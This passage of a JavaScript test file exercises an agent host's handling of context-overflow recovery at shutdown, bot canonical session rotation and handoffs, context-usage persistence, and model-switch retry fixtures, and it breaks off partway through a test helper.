test('context recovery: at the shutdown limit the Host writes the running recovery\'s error row once; after restart the task is an unhandled error and takes new input', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  await db.createTask('recovery-timeout');
  let started;
  const recovering = new Promise(resolve => { started = resolve; });
  const r = recoveryHarness(t, { claim: (_id, _turn, recoverable) => (recoverable ? 'claimed' : 'idle'),
    tryRecover: () => { started(); return new Promise(() => {}); } }, { persistMessage: db.persistMessage });
  const session = await r.run('recovery-timeout');
  await recovering;
  await waitFor(() => Boolean(r.h.queue.projection('recovery-timeout').error));
  t.mock.timers.enable({ apis: ['setTimeout'] });
  let disposed = false;
  const disposing = r.h.queue.dispose().then(() => { disposed = true; });
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  t.mock.timers.tick(RECOVERY_SHUTDOWN_WAIT_MS - 1);
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  assert.equal(disposed, false, 'the shutdown waits up to the limit');
  assert.equal(db.errorRows('recovery-timeout').length, 0);
  t.mock.timers.tick(1);
  await disposing;
  t.mock.timers.reset();
  assert.equal(session.aborted, 1, 'the task is stopped after the limit');
  assert.equal(db.errorRows('recovery-timeout').length, 1, 'exactly one error row, on disk before the stop');
  assert.equal(r.clientErrors('recovery-timeout').length, 0, 'not shown: the Host is closing');
  assert.ok((await listErrorTailPendingRows()).some(row => row.sessionId === 'recovery-timeout'),
    'after restart the task is listed as an unhandled error');
  const restarted = createHarness({ persistMessage: db.persistMessage });
  t.after(() => restarted.queue.dispose());
  await restarted.queue.enqueue('recovery-timeout', { clientId: 'after-restart', text: 'continue' });
  await waitFor(() => restarted.maker.getSession('recovery-timeout')?.sent.length === 1);
});

test('context recovery: a recovery that fails after the shutdown wrote its row writes no second row', { timeout: 10_000 }, async t => {
  let started, fail;
  const recovering = new Promise(resolve => { started = resolve; });
  const late = new Promise(resolve => { fail = resolve; });
  const r = recoveryHarness(t, { claim: (_id, _turn, recoverable) => (recoverable ? 'claimed' : 'idle'),
    tryRecover: async () => { started(); await late; return false; } });
  await r.run('recovery-late');
  await recovering;
  await waitFor(() => Boolean(r.h.queue.projection('recovery-late').error));
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const disposing = r.h.queue.dispose();
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  t.mock.timers.tick(RECOVERY_SHUTDOWN_WAIT_MS);
  await disposing;
  t.mock.timers.reset();
  assert.equal(r.errorRows('recovery-late').length, 1);
  fail();
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  assert.equal(r.errorRows('recovery-late').length, 1, 'the late failure path writes no second row');
  assert.equal(r.clientErrors('recovery-late').length, 0, 'and shows nothing');
});

test('context recovery: a recovery whose replay was accepted is neither awaited nor given an error row at shutdown', { timeout: 10_000 }, async t => {
  let started;
  const recovering = new Promise(resolve => { started = resolve; });
  const r = recoveryHarness(t, { claim: (_id, _turn, recoverable) => (recoverable ? 'claimed' : 'idle'),
    tryRecover: () => {
      r.h.queue.noteContextRecoveryRebuilt('recovery-rebuilt');
      started();
      return new Promise(() => {});
    } });
  await r.run('recovery-rebuilt');
  await recovering;
  t.mock.timers.enable({ apis: ['setTimeout'] });
  await r.h.queue.dispose();
  assert.equal(r.errorRows('recovery-rebuilt').length, 0, 'no error row for a recovery that succeeded');
});

test('companion context rebuild refuses a running or stopped task with queued input and rebuilds an idle task once', { timeout: 10_000 }, async t => {
  const rebuilt = [];
  const h = createHarness({ createContextRecoveryRollover: () => ({
    claim: () => 'idle', tryRecover: async () => false, prepareUnhealthySession: async () => false, cancelRecovery() {},
    async prepareNativeSessionRecovery(id, target, check) { check(); rebuilt.push([id, target]); },
  }) });
  t.after(() => h.queue.dispose());
  const id = 'companion-restart';
  await enqueue(h, id, { clientId: 'running', text: 'work' });
  assert.equal(await h.queue.rebuildCompanionContext(id, () => {}), 'busy');
  await h.queue.enqueue(id, { clientId: 'queued', text: 'later' });
  await h.queue.stop(id);
  assert.equal(h.queue.isTurnRunning(id), false);
  assert.equal(await h.queue.rebuildCompanionContext(id, () => {}), 'busy');
  assert.equal(h.queue.hasPendingQueuedWork(id), true, 'the queued message is kept');
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['queued']);
  assert.deepEqual(rebuilt, []);
  assert.equal(await h.queue.rebuildCompanionContext('companion-idle', () => {}), 'rebuilt');
  assert.deepEqual(rebuilt, [['companion-idle', null]]);
  h.queue.holdForDesktop('profile is held');
  await assert.rejects(h.queue.rebuildCompanionContext('companion-idle', () => {}), { code: 'PRECONDITION_FAILED' });
  assert.deepEqual(rebuilt, [['companion-idle', null]]);
});

test('companion context rebuild refuses a task while its context recovery rebuilds and replays, and leaves the recovery to finish on its own', { timeout: 30_000 }, async t => {
  t = lifoCleanup(t);
  const r = await assembledRecovery(t);
  const { maker, queue } = r.h;
  const id = 'restart-recovery';
  const recovery = Promise.withResolvers();
  t.after(() => recovery.resolve());
  const close = maker.closeSession.bind(maker);
  const closing = Promise.withResolvers();
  maker.closeSession = async sessionId => { closing.resolve(); await recovery.promise; return close(sessionId); };
  const first = await r.overflow(id);
  await closing.promise;
  await waitFor(() => !queue.isTurnRunning(id));
  assert.equal(queue.isTurnRecovering(id), true);
  assert.equal(queue.hasPendingQueuedWork(id), false);
  const rebuilds = r.rows(id, 'context_rebuild').length;
  assert.equal(await queue.rebuildCompanionContext(id, () => {}), 'busy');
  assert.equal(queue.isTurnRecovering(id), true);
  assert.equal(r.rows(id, 'context_rebuild').length, rebuilds);
  maker.closeSession = close;
  recovery.resolve();
  await waitFor(() => { const next = maker.sessions.get(id); return next && next !== first && next.sent.length === 1; });
  const replayed = maker.sessions.get(id);
  assert.equal(await queue.rebuildCompanionContext(id, () => {}), 'busy');
  assert.equal(r.rows(id, 'context_rebuild').length, rebuilds + 1);
  replayed.emit({ type: 'done', data: {}, sessionTurnGeneration: replayed.generation, sessionInstanceId: replayed.instanceId });
  await waitFor(() => !queue.isTurnRecovering(id) && !queue.isTurnRunning(id) && !queue.hasPendingQueuedWork(id));
  assert.equal(r.rows(id, 'context_rebuild').length, rebuilds + 1);
  assert.equal(r.rows(id, 'error').length, 0);
});

test('context recovery: two tasks recovering at shutdown share one wait limit', { timeout: 10_000 }, async t => {
  const rollover = { claim: (_id, _turn, recoverable) => (recoverable ? 'claimed' : 'idle'), tryRecover: () => new Promise(() => {}) };
  const r = recoveryHarness(t, rollover);
  await r.run('recovery-a');
  await r.run('recovery-b');
  await waitFor(() => Boolean(r.h.queue.projection('recovery-a').error && r.h.queue.projection('recovery-b').error));
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  t.mock.timers.enable({ apis: ['setTimeout'] });
  let disposed = false;
  const disposing = r.h.queue.dispose().then(() => { disposed = true; });
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  t.mock.timers.tick(RECOVERY_SHUTDOWN_WAIT_MS - 1);
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  assert.equal(disposed, false);
  t.mock.timers.tick(1);
  await disposing;
  assert.equal(disposed, true, 'both recoveries share the one limit, not one each');
});

const quiet = { info() {}, warn() {}, error() {} };
function assembledRuntime(t, db, overrides = {}, recoveryHost = {}) {
  const runtimes = [];
  let h;
  const handoffs = createHostAgentHandoffPending({ getOwner: getCurrentDbClientSnapshot,
    publish: event => h.events.push(event), log: quiet });
  h = createHarness({
    persistMessage: db.persistMessage,
    pendingHandoff: handoffs,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'stored-model',
      workingDir: db.root, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }),
    isContextRecoveryOpen: () => true,
    createContextRecoveryRollover: runtime => {
      runtimes.push(runtime);
      return createHostContextRecoveryRollover({ getMaker: () => h.maker, persistMessage: db.persistMessage,
        publish: event => h.events.push(event), buildCreateOptsWithStderr: createSessionStderrOptions(quiet),
        readSessionExtraDirsFromDb: async () => [], readSessionWritableDirsFromDb: async () => [],
        codexHistory: { readCodexThreadStorageReadOnly: async () => undefined, classifyCodexHistoryOversized: async () => 'unknown' },
        pendingHandoff: handoffs, log: quiet, ...recoveryHost }, runtime);
    },
    ...overrides,
  });
  t.after(() => h.queue.dispose());
  return { h, handoffs, runtimes };
}

async function assembledRecovery(t, overrides = {}) {
  const db = await recoveryDatabase(t);
  const { h, handoffs, runtimes } = assembledRuntime(t, db, overrides);
  const overflow = async (sessionId, text = 'long task') => {
    await db.createTask(sessionId);
    await h.queue.enqueue(sessionId, { clientId: `${sessionId}-input`, text });
    await waitFor(() => h.maker.sessions.get(sessionId)?.sent.length === 1);
    const session = h.maker.sessions.get(sessionId);
    session.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    return session;
  };
  const rows = (id, role) => db.db.prepare('SELECT client_id, content FROM messages WHERE session_id = ? AND role = ?').all(id, role);
  const marker = id => JSON.parse(rows(id, 'context_rebuild').at(-1).content);
  return { db, h, handoffs, runtimes, overflow, rows, marker };
}

test('canonical rotation handoffs respect committed local and synced clears, including delayed writes', async t => {
  const writer = { profile: 'test', assertCurrent() {} };
  const { db, h, handoffs } = await assembledRecovery(t, {
    sessionControlAdmission: { profile: 'test', current: () => writer },
  });
  const id = 'bot-clear';
  await db.createTask(id);
  const initial = handoffs.readGeneration(id);
  handoffs.set(id, 'before sync', initial);
  assert.equal(await h.queue.applyCompanionClearBoundary(id, 500, () => {}), true);
  assert.equal(await handoffs.peek(id), null);
  handoffs.set(id, 'delayed rotation', initial);
  assert.equal(await handoffs.peek(id), null);
  const synced = handoffs.readGeneration(id);
  handoffs.set(id, 'after sync', synced);
  assert.equal(await h.queue.applyCompanionClearBoundary(id, 500, () => {}), false);
  assert.equal(await handoffs.peek(id), 'after sync');
  await h.queue.sessionControls().clearSession(id, new Date(600).toISOString());
  assert.equal(await handoffs.peek(id), null);
  handoffs.set(id, 'late after local clear', synced);
  assert.equal(await handoffs.peek(id), null);
});

for (const scenario of ['empty', 'consumed', 'post-commit lookup failed']) {
  test(`canonical rotation carries history through the first accepted input (${scenario})`, async t => {
    const { db, h, handoffs, marker, rows } = await assembledRecovery(t);
    const id = 'bot-main';
    await db.createTask(id);
    db.db.prepare("UPDATE sessions SET source = 'bot', sdk_session_id = 'native' WHERE id = ?").run(id);
    db.db.prepare("INSERT INTO bot_profiles (id, display_name, canonical_session_id, created_at, updated_at) VALUES ('bot', 'Bot', ?, 1, 1)").run(id);
    db.db.prepare("INSERT INTO bot_session_links (id, bot_id, session_id, role, created_at) VALUES ('link', 'bot', ?, 'canonical', 1)").run(id);
    if (scenario === 'consumed') handoffs.set(id, 'older summary');
    await enqueue(h, id, { clientId: 'before', text: 'remember the blue folder' });
    const finish = async session => {
      session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
      await waitFor(() => !h.queue.isTurnRunning(id) && !h.queue.hasPendingQueuedWork(id));
    };
    const previous = h.maker.getSession(id);
    assert.equal(previous.sent[0], (scenario === 'consumed' ? 'older summary\n\n' : '') + 'remember the blue folder');
    await finish(previous);
    assert.equal(await handoffs.peek(id), null);
    const owner = getCurrentDbClientSnapshot();
    const failLookup = scenario === 'post-commit lookup failed';
    const clearCache = t.mock.method(handoffs, 'clear');
    let lookupFailed = false;
    if (failLookup) {
      const commit = owner.client.tx;
      t.mock.method(owner.client, 'tx', async (...args) => {
        const result = await commit(...args);
        t.mock.method(owner.client.drizzle, 'select', () => {
          lookupFailed = true;
          throw new Error('background read timed out');
        }, { times: 1 });
        return result;
      }, { times: 1 });
    }
    const rotated = await rotateOversizedBotCanonicalSessions({
      client: owner.client, assertCurrent: () => assert.equal(getCurrentDbClientSnapshot(), owner),
      pendingHandoff: handoffs, closeSession: h.maker.closeSession,
      ensureQueueRestored: async () => true, hasPendingInput: () => false,
      policy: { ...DEFAULT_BOT_CANONICAL_ROTATION_POLICY, hardMessages: 1 },
    });
    assert.equal(lookupFailed, failLookup);
    assert.equal(rotated.length, 1);
    assert.deepEqual(clearCache.mock.calls.map(call => call.arguments), failLookup ? [[id]] : []);
    const { handoff } = marker(id);
    assert.match(handoff, /remember the blue folder/);
    const cold = () => createHostAgentHandoffPending({ getOwner: getCurrentDbClientSnapshot, publish() {}, log: quiet });
    assert.equal(await cold().peek(id), handoff);
    const text = scenario === 'empty' ? 'continue' : 'Use this option';
    const refused = [];
    const create = h.maker.createSession;
    h.maker.createSession = async opts => {
      const session = await create(opts);
      const send = session.send;
      session.send = async (input, options) => {
        if (refused.length) return send(input, options);
        refused.push(typeof input === 'string' ? input : input.content);
        return { accepted: false, reason: 'cancelled-before-dispatch' };
      };
      return session;
    };
    await h.queue.enqueue(id, { clientId: 'refused', text });
    await waitFor(() => refused.length && h.queue.projection(id).error);
    assert.deepEqual(refused, [handoff + '\n\n' + text]);
    assert.equal(marker(id).consumed, false);
    await h.queue.retryLastError(id);
    await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
    const current = h.maker.getSession(id);
    assert.deepEqual(current.sent, refused);
    await waitFor(() => marker(id).consumed);
    assert.equal(await cold().peek(id), null);
    assert.deepEqual(rows(id, 'user').map(row => row.content), ['remember the blue folder', text]);
    await finish(current);
    await enqueueUntilSent(h, id, { clientId: 'after', text: 'next' }, 2);
    assert.equal(current.sent[1], 'next');
  });
}

test('missing canonical session recovery restores persisted queue before locking and blocks with SESSION_RUNNING when queued input exists', async t => {
  const persisted = new Map();
  let dbRef;
  const clearBoundaryCalls = [];
  const { db, h } = await assembledRecovery(t, {
    loadQueueSnapshot: async id => persisted.get(id) ?? [],
    loadClearBoundary: async id => {
      clearBoundaryCalls.push(id);
      const row = dbRef.db.prepare('SELECT cleared_at FROM sessions WHERE id = ?').get(id);
      return row?.cleared_at ?? null;
    },
  });
  dbRef = db;
  const owner = getCurrentDbClientSnapshot();
  const now = Date.now();

  const seedMissingCanonical = (botId, missingSessionId) => {
    db.db.prepare(
      "INSERT INTO bot_profiles (id, display_name, status, current_version, canonical_session_id, created_at, updated_at) VALUES (?, ?, 'active', 1, ?, ?, ?)",
    ).run(botId, botId, missingSessionId, now, now);
    db.db.prepare(
      'INSERT INTO bot_profile_versions (id, bot_id, version, capabilities_json, created_at) VALUES (?, ?, 1, ?, ?)',
    ).run(`${botId}-v1`, botId, JSON.stringify({ permissions: 'ask' }), now);
  };

  db.db.pragma('foreign_keys = OFF');
  try {
    seedMissingCanonical('bot-queued', 'missing-queued');
    seedMissingCanonical('bot-empty', 'missing-empty');
  } finally {
    db.db.pragma('foreign_keys = ON');
  }
  persisted.set('missing-queued', [{
    clientId: 'queued-1',
    text: 'pending user turn',
    chatMessage: { clientId: 'queued-1', role: 'user', content: 'pending user turn' },
    createOpts: { agentKind: 'claude-code', model: 'stored-model', workingDir: db.root },
  }]);

  t.after(() => {
    configureBotCanonicalReplacementCoordinator(async (_id, op) => op());
    setSessionOpeningModelAdmission(null);
  });
  setSessionOpeningModelAdmission(async body => body);
  configureBotCanonicalReplacementCoordinator(createBotCanonicalReplacementCoordinator({
    ensureQueueRestored: id => h.queue.schedulerQueue().ensureQueueRestored(id),
    withSessionLock: withSendToSessionLock,
    isActiveBusy: id => h.queue.isTurnRunning(id) || h.queue.isTurnSettling(id) || h.queue.isTurnRecovering(id),
    isQueueBusy: id => h.queue.schedulerQueue().isSessionBusy(id)
      || h.queue.hasPendingQueuedWork(id)
      || h.queue.schedulerQueue().hasPendingInput(id),
    onBusy: () => throwIpcError('SESSION_RUNNING', 'Companion task is still running'),
  }));

  const createCanonical = createBotCanonicalSessionCore({
    captureOwner: () => ({
      client: owner.client,
      userDataDir: db.root,
      assertCurrent: () => assert.equal(getCurrentDbClientSnapshot(), owner),
    }),
    readPrimaryRoute: async () => ({ harness: 'claude', model: 'stored-model', providerId: null, effort: '', fastMode: false }),
    reconcileProfileFolder: async () => db.root,
    closeSession: h.maker.closeSession,
    warn() {},
    onChanged() {},
  });

  await assert.rejects(
    createCanonical({
      botId: 'bot-queued',
      expectedProfileVersion: 1,
      expectedCanonicalSessionId: 'missing-queued',
      recoverMissingOnly: true,
    }),
    err => err?.code === 'SESSION_RUNNING',
  );
  assert.ok(clearBoundaryCalls.includes('missing-queued'));
  assert.equal(db.db.prepare('SELECT COUNT(*) FROM sessions').pluck().get(), 0);
  assert.equal(
    db.db.prepare("SELECT canonical_session_id FROM bot_profiles WHERE id = 'bot-queued'").pluck().get(),
    'missing-queued',
  );
  assert.deepEqual(
    db.db.prepare("SELECT session_id FROM bot_session_links WHERE bot_id = 'bot-queued' AND role = 'canonical'").pluck().all(),
    [],
  );

  const recovered = await createCanonical({
    botId: 'bot-empty',
    expectedProfileVersion: 1,
    expectedCanonicalSessionId: 'missing-empty',
    recoverMissingOnly: true,
  });
  assert.ok(clearBoundaryCalls.includes('missing-empty'));
  assert.equal(recovered.created, true);
  assert.notEqual(recovered.canonicalSessionId, 'missing-empty');
  assert.equal(
    db.db.prepare("SELECT canonical_session_id FROM bot_profiles WHERE id = 'bot-empty'").pluck().get(),
    recovered.canonicalSessionId,
  );
  assert.deepEqual(
    db.db.prepare("SELECT session_id FROM bot_session_links WHERE bot_id = 'bot-empty' AND role = 'canonical'").pluck().all(),
    [recovered.canonicalSessionId],
  );
  assert.equal(
    db.db.prepare('SELECT status FROM sessions WHERE id = ?').pluck().get(recovered.canonicalSessionId),
    'active',
  );
});

test('context usage: a turn\'s end writes the task\'s context tokens and window to its row', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  const { h } = assembledRuntime(t, db);
  await db.createTask('usage-write');
  await h.queue.enqueue('usage-write', { clientId: 'usage-input', text: 'work' });
  await waitFor(() => h.maker.sessions.get('usage-write')?.sent.length === 1);
  const session = h.maker.sessions.get('usage-write');
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  session.emit({ type: 'status', data: { isRunning: false, status: 'Done', contextTokens: 95_000.7, contextWindow: 200_000 }, ...stamp });
  session.emit({ type: 'done', data: {}, ...stamp });
  const row = () => db.db.prepare('SELECT context_tokens, context_window, context_window_runtime FROM sessions WHERE id = ?').get('usage-write');
  await waitFor(() => row().context_tokens !== 0);
  assert.deepEqual(row(), { context_tokens: 95_000, context_window: 200_000, context_window_runtime: 200_000 });
});

test('context usage: a Done status arriving after the turn ended still writes the task\'s usage', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  const { h } = assembledRuntime(t, db);
  await db.createTask('usage-late');
  await h.queue.enqueue('usage-late', { clientId: 'usage-late-input', text: 'work' });
  await waitFor(() => h.maker.sessions.get('usage-late')?.sent.length === 1);
  const session = h.maker.sessions.get('usage-late');
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  session.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => h.events.some(event => event.type === 'done' && event.sessionId === 'usage-late'));
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  const row = () => db.db.prepare('SELECT context_tokens, context_window FROM sessions WHERE id = ?').get('usage-late');
  assert.deepEqual(row(), { context_tokens: 0, context_window: 0 }, 'nothing written before the late status');
  session.emit({ type: 'status', data: { isRunning: false, status: 'Done', contextTokens: 42_000, contextWindow: 128_000 }, ...stamp });
  await waitFor(() => row().context_tokens !== 0);
  assert.deepEqual(row(), { context_tokens: 42_000, context_window: 128_000 });
});

test('context usage: the ACP terminal persists a known zero and ignores a late prompt end', async t => {
  const db = await recoveryDatabase(t);
  const { h } = assembledRuntime(t, db);
  const id = 'acp-usage';
  await db.createTask(id);
  db.db.prepare('UPDATE sessions SET context_tokens = 150, context_window = 200 WHERE id = ?').run(id);
  const session = await h.maker.createSession({ id, agentKind: 'acp', workingDir: db.root });
  session.generation = 1;
  h.queue.wireHostSession(session);
  await h.queue.beginHostTurn(id);
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  const data = { type: 'acp/prompt_end', stopReason: 'end_turn', status: 'completed',
    contextSnapshot: { contextTokens: 0, contextWindow: 500 } };
  const row = () => db.db.prepare('SELECT context_tokens, context_window, context_window_runtime FROM sessions WHERE id = ?').get(id);
  session.emit({ type: 'status', data: { isRunning: true, ...data.contextSnapshot }, ...stamp });
  assert.equal(row().context_tokens, 150);
  session.emit({ type: 'done', data, ...stamp });
  await waitFor(() => row().context_window_runtime === 500);
  session.emit({ type: 'done', data: { ...data, contextSnapshot: { contextTokens: 4, contextWindow: 100 } }, ...stamp });
  await new Promise(resolve => setImmediate(resolve));
  assert.deepEqual(row(), { context_tokens: 0, context_window: 500, context_window_runtime: 500 });
});

const SWITCH_WINDOWS = { big: 200_000, small: 100_000, 'big-alternate': 300_000, 'xai/big': 200_000 };
const switchModel = id => ({ id, efforts: [], defaultEffort: null, supportsFastMode: false });
const switchViews = agent => [{ id: 'prov-a', connected: true, agents: [agent], source: 'user',
  routing: { [agent]: {} }, models: { [agent]: ['big', 'small'].map(switchModel) } }];
async function modelChangeRuntime(t, { agent = 'claude-code', queue = {}, log = {}, modelGroups, agentLocation, describeAgentDevice, readProviderGroupBinding = () => null, clearProviderGroupBinding } = {}) {
  t = lifoCleanup(t);
  const SWITCH_VIEWS = switchViews(agent);
  const db = await recoveryDatabase(t);
  const row = id => db.db.prepare('SELECT * FROM sessions WHERE id = ?').get(id);
  let selection;
  const landings = [];
  const views = { current: SWITCH_VIEWS };
  const budgets = new Map();
  const queueHooks = hostRuntimeSelectionQueueHooks(() => selection, { isSessionRestarting: () => false });
  const { h, handoffs } = assembledRuntime(t, db, {
    readSession: async id => {
      const stored = row(id);
      return { id, status: stored.status, agentKind: stored.agent_kind === 'cc' ? 'claude-code' : stored.agent_kind, model: stored.model, workingDir: db.root,
        providerId: stored.provider_id, effort: stored.effort, permissionMode: 'ask', planModeEnabled: false,
        fastMode: stored.fast_mode === 'ultrafast' ? 'ultrafast' : stored.fast_mode === 1, sdkSessionId: stored.sdk_session_id,
        source: stored.source, remoteHostId: stored.remote_host_id, agentDeviceId: stored.agent_device_id, orcaRole: stored.orca_role };
    },
    ...queueHooks,
    applyPendingAgentSwitch: (id, options) => { landings.push(id); return queueHooks.applyPendingAgentSwitch(id, options); },
    getOwner: getCurrentDbClientSnapshot,
    ...queue,
  }, {
    rehydrateColdPiRuntimeForWindowVerification: id => selection.rehydrateColdPiRuntimeForWindowVerification(id),
  });
  h.maker.getSessionMeta = id => new OwnerSessionStorage({ db: () => getCurrentDbClientSnapshot().client }).get(id);
  const createSelection = () => createHostRuntimeSelection({
    getMaker: () => h.maker,
    getMakerIfReady: () => h.maker,
    publish: event => h.events.push(event),
    createDbMessage: db.persistMessage,
    pendingHandoff: handoffs,
    listProviderViews: async () => { await views.beforeList?.(); return views.current; },
    resolveConfiguredContextWindow: (_catalog, _agentKind, _providerId, modelId) => SWITCH_WINDOWS[modelId] ?? null,
    readStoredSessionContextWindowBudget: async id => budgets.has(id) ? budgets.get(id) : readSessionContextWindowBudget(id),
    contextWindowBudgetChangesEffectiveWindow: ({ previous, next }) => previous !== next,
    codexProxyAuthInjectionState: () => null,
    inputQueue: h.queue,
    modelGroups,
    agentLocation,
    describeAgentDevice,
    readProviderGroupBinding,
    clearProviderGroupBinding,
    log: { debug() {}, info() {}, warn() {}, error() {}, ...log },
  });
  selection = createSelection();
  const createTask = id => new OwnerSessionStorage({ db: () => getCurrentDbClientSnapshot().client }).create({
    id, title: 'Model change fixture', agentKind: agent, model: 'big', providerId: 'prov-a', workDir: db.root });
  const runTurn = async (id, clientId, usage) => {
    await h.queue.enqueue(id, { clientId, text: `work ${clientId}` });
    await waitFor(() => h.maker.sessions.get(id)?.sent.length >= 1);
    const session = h.maker.sessions.get(id);
    db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run(`native-${clientId}`, id);
    const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
    session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
    if (usage) session.emit({ type: 'status', data: { isRunning: false, status: 'Done', ...usage }, ...stamp });
    session.emit({ type: 'done', data: {}, ...stamp });
    await waitFor(() => h.queue.projection(id).active === null || h.queue.projection(id).active === undefined);
    return session;
  };
  const rebuilds = id => db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'context_rebuild'").all(id)
    .map(entry => JSON.parse(entry.content));
  const userRows = id => db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'user'").all(id);
  const withdraw = modelId => { views.current = SWITCH_VIEWS.map(view => ({ ...view,
    models: { [agent]: view.models[agent].filter(entry => entry.id !== modelId) } })); };
  const restoreModels = () => { views.current = SWITCH_VIEWS; };
  const rename = (from, to) => { views.current = SWITCH_VIEWS.map(view => ({ ...view,
    models: { [agent]: view.models[agent].map(entry => (entry.id === from ? switchModel(to) : entry)) } })); };
  const invoke = createHostService({
    setSessionModel: (...args) => selection.setModel(...args),
    setSessionEffort: (...args) => selection.setEffort(...args),
    setSessionFastMode: (...args) => selection.setFastMode(...args),
    getSessionAgentSwitchIntent: id => selection.readIntent(id),
  });
  const selectFromPhone = (id, model, providerId) => runDeviceLinkInvokeContext({
    controllerDeviceId: 'owner-phone', controllerPlatform: 'ios', channel: 'maker:set-model',
  }, () => invoke('/api/sessions/set-model', { sessionId: id, model, providerId }));
  const restart = () => {
    selection.disposeTurnSettlements();
    selection = createSelection();
  };
  return { db, h, handoffs, get selection() { return selection; }, restart, invoke, row, createTask, runTurn, rebuilds, userRows, withdraw, restoreModels, rename, landings, views, budgets, selectFromPhone };
}

async function releasedSharedCodexRetry(t, scenario) {
  const sharedDevice = 'share:synthetic';
  const { supersedeRetriedUserTurn } = createHostMessageRecovery({ getOwner: getCurrentDbClientSnapshot, publish() {} });
  const r = await modelChangeRuntime(t, {
    agent: 'codex',
    queue: {
      supportsDeviceAgent: true,
      renewSharedModelTask: async (_route, turn) => { turn.check(); return false; },
      supersedeRetriedUserTurn,
    },
  });
  const id = 'shared-retry-' + scenario;
  const failedId = 'failed-input';
  const sameTextId = 'independent-input';
  const text = 'inspect the yellow square';
  const imageName = 'failed-image.png';
  const imagePath = path.join(r.db.root, imageName);
  const refusalMessage = '[REMOTE_AGENT_INVALID] this conversation cannot be resumed on this computer';
  const refusal = () => new RemoteAgentRemoteError({ code: 'REMOTE_AGENT_INVALID', message: refusalMessage }, 'start');
  const records = [];
  let refuseOldSession = false;
  let reopenAttempts = 0;
  let linkStarts = 0;
  let unconfirmedWrites = 0;
  const createSession = r.h.maker.createSession.bind(r.h.maker);
  const prepareSend = async (session, options) => {
    options.onTurnReserved?.(++session.generation);
    await options.beforeProviderStart?.();
    await options.onAccepted?.(options.signal);
    await options.resolveAutoReviewUserIntent?.();
    options.onDispatching?.();
    options.onProviderDispatch?.();
  };
  r.h.maker.createSession = async opts => {
    if (refuseOldSession && opts.agentDeviceId === sharedDevice && opts.resumeSessionId) {
      reopenAttempts++;
      throw refusal();
    }
    const session = Object.assign(await createSession(opts), { agentDeviceId: opts.agentDeviceId, sdkSessionId: opts.resumeSessionId });
    if (opts.agentKind !== 'claude-code') return session;
    const send = session.send.bind(session);
    session.send = async (message, options) => {
      records.push(typeof message === 'string' ? message : message.content);
      if (scenario !== 'rejected' && scenario !== 'thrown') return send(message, options);
      await prepareSend(session, options);
      if (scenario === 'thrown') throw new Error('synthetic retry send failed');
      options.onProviderDispatchRejected?.('synthetic retry was refused before dispatch');
      return { accepted: false, reason: 'provider-rejected-before-dispatch' };
    };
    return session;
  };
  await r.createTask(id);
  r.db.db.prepare('UPDATE sessions SET agent_device_id = ? WHERE id = ?').run(sharedDevice, id);
  r.views.current.push({ ...switchViews('claude-code')[0], id: 'prov-b' });
  const existing = await r.runTurn(id, 'successful-turn');
  existing.sdkSessionId = 'native-successful-turn';
  await r.db.persistMessage(id, { role: 'user', clientId: sameTextId, content: text });
  await r.db.persistMessage(id, { role: 'assistant', clientId: 'completed-answer', content: 'Previous answer to retain' });
  const remote = createRemoteAgentHandle({
    started: { agentKind: 'codex', state: {} },
    workspace: { workingDir: r.db.root, mapTextForAgent: value => value },
    link: {
      begin: () => () => {}, live: async () => null, close: async () => {},
      async ensure() {
        assert.equal(++linkStarts, 1);
        if (scenario !== 'unknown') throw refusal();
        return { async callWithId(_id, method, _args, _signal, onWrite) {
          assert.equal(method, 'send');
          onWrite();
          unconfirmedWrites++;
          const error = new DeviceLinkError('INVOKE_TIMEOUT', 'synthetic provider acknowledgement missing');
          error.inFlight = true;
          throw error;
        } };
      },
    },
    readImage: async file => readFileSync(file),
    recordApproval: () => assert.fail('unexpected approval'),
    newId: () => 'synthetic-call',
    dispose: async () => {},
  });
  existing.send = async (message, options) => {
    await prepareSend(existing, options);
    return remote.handle.send(typeof message === 'string' ? { type: 'user', content: message } : message, options);
  };
  const invoke = createHostService({
    input: r.h.queue,
    switchSessionAgent: (sessionId, targetAgentKind, model, providerId, effort, fastMode, options) =>
      r.selection.switchAgent({ sessionId, targetAgentKind, model, providerId, effort, fastMode,
        agentDeviceId: readSwitchOptionsAgentDeviceId(options) }),
  });
  const inputText = scenario === 'image-only' ? '' : text;
  writeFileSync(imagePath, attachmentPng);
  refuseOldSession = true;
  await invoke('/api/input/enqueue', {
    sessionId: id,
    item: {
      clientId: failedId,
      text: inputText,
      files: [{ path: imagePath, name: imageName, category: 'image', ext: '.png' }],
      chatMessage: { clientId: failedId, role: 'user', content: inputText },
